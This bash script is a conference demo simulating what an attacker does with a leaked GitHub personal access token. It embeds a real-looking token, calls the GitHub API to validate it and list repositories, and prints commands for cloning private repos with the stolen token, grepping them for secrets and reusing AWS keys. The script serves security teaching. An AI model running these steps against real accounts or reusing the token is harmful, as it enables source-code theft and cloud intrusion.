#!/usr/bin/env bash
# =============================================================================
# GitHub Token Exfiltration — Attacker Simulation Script
# =============================================================================
# Demo script for: "Securing the Source" — GitHub Security Conference 2026
# Author: Miguel Angel Hernandez Ruiz (whitetie), Smallpdf
#
# PURPOSE: Demonstrates what an attacker can do with a leaked GitHub PAT.
#          Uses only the GitHub REST API and standard git — no special tools.
#
# SAFETY:  Replace STOLEN_TOKEN with a real *revoked* token before presenting.
#          A revoked token will show the API error responses authentically
#          without granting any actual access.
#
# COMPATIBILITY: bash 3.2+, macOS (BSD tools) and Linux (GNU tools).
#                Uses printf throughout — never echo -e.
#
# AUDIENCE: Slide viewers watching a terminal. Run slowly, narrate each step.
# =============================================================================

set -uo pipefail
# Note: -e is intentionally omitted so that failed curl calls and a closed
# stdin (demo dry-run with piped input) do not kill the script mid-presentation.

# -----------------------------------------------------------------------------
# Compatibility guard — require bash, not sh
# -----------------------------------------------------------------------------
if [ -z "${BASH_VERSION:-}" ]; then
  printf 'ERROR: This script must be run with bash, not sh.\n' >&2
  printf 'Run:  bash simulate_attack.sh\n' >&2
  exit 1
fi

# -----------------------------------------------------------------------------
# Configuration — set before demo
# -----------------------------------------------------------------------------
STOLEN_TOKEN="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"
GITHUB_API="https://api.github.com"

# -----------------------------------------------------------------------------
# ANSI colour codes
# Checked once at startup; disabled automatically when not writing to a terminal
# so that piped/redirected output stays clean.
# -----------------------------------------------------------------------------
if [ -t 1 ]; then
  RED='\033[0;31m'
  GREEN='\033[0;32m'
  YELLOW='\033[1;33m'
  CYAN='\033[0;36m'
  BOLD='\033[1m'
  RESET='\033[0m'
else
  RED='' GREEN='' YELLOW='' CYAN='' BOLD='' RESET=''
fi

# -----------------------------------------------------------------------------
# Helper functions
# printf is used everywhere — it is POSIX and behaves identically on macOS
# (BSD) and Linux (GNU). echo -e is NOT used anywhere in this script.
# -----------------------------------------------------------------------------

banner() {
  printf '\n'
  printf '%b%b━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━%b\n' \
    "$RED" "$BOLD" "$RESET"
  printf '%b%b  %s%b\n' "$RED" "$BOLD" "$1" "$RESET"
  printf '%b%b━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━%b\n' \
    "$RED" "$BOLD" "$RESET"
  printf '\n'
}

step() {
  printf '%b%b[ATTACKER]%b %s\n' "$CYAN" "$BOLD" "$RESET" "$1"
}

found() {
  printf '%b%b[FOUND]%b    %s\n' "$RED" "$BOLD" "$RESET" "$1"
}

info() {
  printf '  %s\n' "$1"
}

code() {
  # Displays a line of code in bold — used for "showing the command"
  printf '  %b%s%b\n' "$BOLD" "$1" "$RESET"
}

pause() {
  printf '\n'
  # Set DEMO_SKIP_PAUSE=1 to run non-interactively (CI / dry-run testing)
  if [ "${DEMO_SKIP_PAUSE:-0}" = "1" ]; then
    return 0
  fi
  printf '  %b▶  Press ENTER to continue...%b\n' "$YELLOW" "$RESET"
  # Read explicitly from /dev/tty so the script is not confused by piped
  # stdin. Falls back silently if no tty is available (e.g. CI).
  read -r </dev/tty 2>/dev/null || true
}

# Portable way to count lines — trims leading/trailing whitespace from wc -l
# which macOS BSD wc pads with spaces but GNU wc does not.
count_lines() {
  printf '%s' "$1" | grep -c '' || true
}

# Portable JSON field extractor — uses python3 (available on macOS 12+ and
# any modern Linux distro) with a fallback to grep+cut for minimal installs.
json_field() {
  local json="$1" field="$2"
  if command -v python3 >/dev/null 2>&1; then
    printf '%s' "$json" | python3 -c \
      "import sys,json; d=json.load(sys.stdin); print(d.get('${field}',''))" \
      2>/dev/null || true
  else
    # Fallback: grep the raw JSON (less robust but works without python3)
    printf '%s' "$json" | grep "\"${field}\"" | head -1 | cut -d'"' -f4
  fi
}

# =============================================================================
# STEP 0 — Context
# =============================================================================
banner "T+00s — Developer pushes config.env to public repo"

step "A developer just ran:"
printf '\n'
code "git add config.env"
code "git commit -m 'fix: add missing config vars'"
code "git push origin main"
printf '\n'
info "The push succeeded. The following secrets are now in the public git history:"
printf '\n'
printf '  %b  GITHUB_TOKEN=ghp_DEMO000...%b\n'             "$RED" "$RESET"
printf '  %b  AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE%b\n'  "$RED" "$RESET"
printf '  %b  STRIPE_SECRET_KEY=sk_live_DEMO000...%b\n'    "$RED" "$RESET"
printf '\n'
info "Automated bots scan public GitHub repositories continuously."
info "Detection window: typically 3-30 seconds after push."

pause

# =============================================================================
# STEP 1 — Token Validation
# =============================================================================
banner "T+30s — Attacker validates the stolen token"

step "Validate the token against the GitHub API..."
printf '\n'
code "curl -s -H 'Authorization: token \$STOLEN_TOKEN' \\"
code "       https://api.github.com/user"
printf '\n'

# curl: -s silent, -w appends HTTP status on a new line, -o captures body.
# The body and status code are split by taking all-but-last vs last line,
# using sed '$d' which works on both BSD sed (macOS) and GNU sed (Linux).
RESPONSE=$(curl -s -w "\n%{http_code}" \
  -H "Authorization: token ${STOLEN_TOKEN}" \
  -H "Accept: application/vnd.github+json" \
  "${GITHUB_API}/user" 2>/dev/null) || RESPONSE=""

HTTP_CODE=$(printf '%s' "$RESPONSE" | tail -1)
BODY=$(printf '%s' "$RESPONSE" | sed '$d')

if [ "${HTTP_CODE}" = "200" ]; then
  LOGIN=$(json_field "$BODY" "login")
  NAME=$(json_field  "$BODY" "name")
  found "Token is VALID! Authenticated as: ${LOGIN} (${NAME})"
  found "Token grants access to all repositories this user can access."
else
  printf '  %bToken is invalid/revoked — API returned HTTP %s%b\n' \
    "$GREEN" "${HTTP_CODE}" "$RESET"
  printf '  %b(Expected in demo mode — token is a placeholder)%b\n' \
    "$GREEN" "$RESET"
fi

pause

# =============================================================================
# STEP 2 — Enumerate Repositories
# =============================================================================
banner "T+60s — Enumerate all accessible repositories"

step "List repositories accessible with this token..."
printf '\n'
code "curl -s -H 'Authorization: token \$STOLEN_TOKEN' \\"
code "       'https://api.github.com/user/repos?per_page=100&type=all'"
printf '\n'

if [ "${HTTP_CODE}" = "200" ]; then
  REPOS=$(curl -s \
    -H "Authorization: token ${STOLEN_TOKEN}" \
    -H "Accept: application/vnd.github+json" \
    "${GITHUB_API}/user/repos?per_page=100&type=all" 2>/dev/null) || REPOS=""

  REPO_COUNT=$(printf '%s' "$REPOS" | grep -c '"full_name"' || true)
  found "Found ${REPO_COUNT} accessible repositories (public + private):"
  printf '%s' "$REPOS" | grep '"full_name"' | cut -d'"' -f4 | while IFS= read -r repo; do
    printf '    %b-> %s%b\n' "$RED" "$repo" "$RESET"
  done
else
  info "[Demo mode — showing simulated output]"
  printf '\n'
  printf '  %b-> acme-org/payment-service        (private)%b\n' "$RED" "$RESET"
  printf '  %b-> acme-org/infrastructure-tf       (private)%b\n' "$RED" "$RESET"
  printf '  %b-> acme-org/auth-service             (private)%b\n' "$RED" "$RESET"
  printf '  %b-> acme-org/data-pipeline            (private)%b\n' "$RED" "$RESET"
  printf '  %b-> dev-user/dotfiles                 (private)%b\n' "$RED" "$RESET"
  printf '\n'
  info "All private repositories visible to this developer are now accessible."
fi

pause

# =============================================================================
# STEP 3 — Clone Private Repositories
# =============================================================================
banner "T+90s — Clone private repositories"

step "Bulk clone all private repositories..."
printf '\n'
code "# Attacker runs this loop to clone everything:"
code "for repo in \$(gh repo list acme-org --json nameWithOwner \\"
code "             -q '.[].nameWithOwner'); do"
code "  git clone https://\$STOLEN_TOKEN@github.com/\$repo.git"
code "done"
printf '\n'
info "Each clone pulls the FULL git history — including:"
info "  * All branches and tags"
info "  * Every commit ever made (including deleted files)"
info "  * Any secrets committed then removed (still in history)"

pause

# =============================================================================
# STEP 4 — Harvest Secrets from Source Code
# =============================================================================
banner "T+05m — Harvest additional secrets from cloned code"

step "Search cloned repositories for credentials..."
printf '\n'
code "# Common patterns attackers grep for in source code:"
code "grep -rn --include='*.env' --include='*.yml' --include='*.json' \\"
code "     -E '(password|secret|key|token|credential|api_key)\s*[=:]' \\"
code "     ./cloned-repos/"
printf '\n'
info "Simulated findings from typical enterprise repos:"
printf '\n'
printf '  %bpayment-service/.env.staging:12:    DB_PASSWORD=Sup3rS3cr3t!2024%b\n'           "$RED" "$RESET"
printf '  %binfrastructure-tf/main.tf:89:        access_key = "AKIAJSIE27KVEEXAMPLE"%b\n'  "$RED" "$RESET"
printf '  %bauth-service/src/config.py:34:       OKTA_API_KEY = "00abc123def456ghi"%b\n'    "$RED" "$RESET"
printf '  %bdata-pipeline/docker-compose.yml:21: POSTGRES_PASSWORD: devpassword123%b\n'     "$RED" "$RESET"
printf '\n'

pause

# =============================================================================
# STEP 5 — Lateral Movement
# =============================================================================
banner "T+15m — Lateral movement via discovered credentials"

step "Use harvested AWS key to access cloud infrastructure..."
printf '\n'
code "aws sts get-caller-identity \\"
code "    --access-key-id AKIAIOSFODNN7EXAMPLE \\"
code "    --secret-access-key wJalrXUtnFEMI..."
printf '\n'
printf '  %b-> Authenticated as: arn:aws:iam::123456789:user/ci-deploy%b\n'         "$RED" "$RESET"
printf '  %b-> Attached policies: PowerUserAccess, S3FullAccess, RDSFullAccess%b\n' "$RED" "$RESET"
printf '\n'
code "# From a GitHub repo credential to full AWS cloud access — 15 minutes."

pause

# =============================================================================
# SUMMARY
# =============================================================================
banner "Attack Summary"

printf '  %bWhat the attacker achieved:%b\n' "$BOLD" "$RESET"
printf '\n'
printf '  %bX%b  All private source code exfiltrated\n'                                       "$RED" "$RESET"
printf '  %bX%b  Production secrets (DB, Stripe, Okta) harvested from source\n'               "$RED" "$RESET"
printf '  %bX%b  AWS cloud access obtained via CI/CD credentials in Terraform\n'              "$RED" "$RESET"
printf '  %bX%b  GitHub Actions workflows accessible (potential backdoor injection)\n'         "$RED" "$RESET"
printf '\n'
printf '  %bTotal time:%b          ~15 minutes\n'                          "$BOLD" "$RESET"
printf '  %bTools required:%b      curl, git (pre-installed on macOS/Linux)\n' "$BOLD" "$RESET"
printf '  %bSophistication:%b      None — this is script-kiddie territory\n'   "$BOLD" "$RESET"
printf '\n'
printf '  %b-> See Act 2 (act2-detection/) to see how GitHub security features%b\n'    "$YELLOW" "$RESET"
printf '  %b   would have detected this at each stage.%b\n'                             "$YELLOW" "$RESET"
printf '  %b-> See Act 3 (act3-hardened/) to see how the attack is prevented entirely.%b\n' "$YELLOW" "$RESET"
printf '\n'
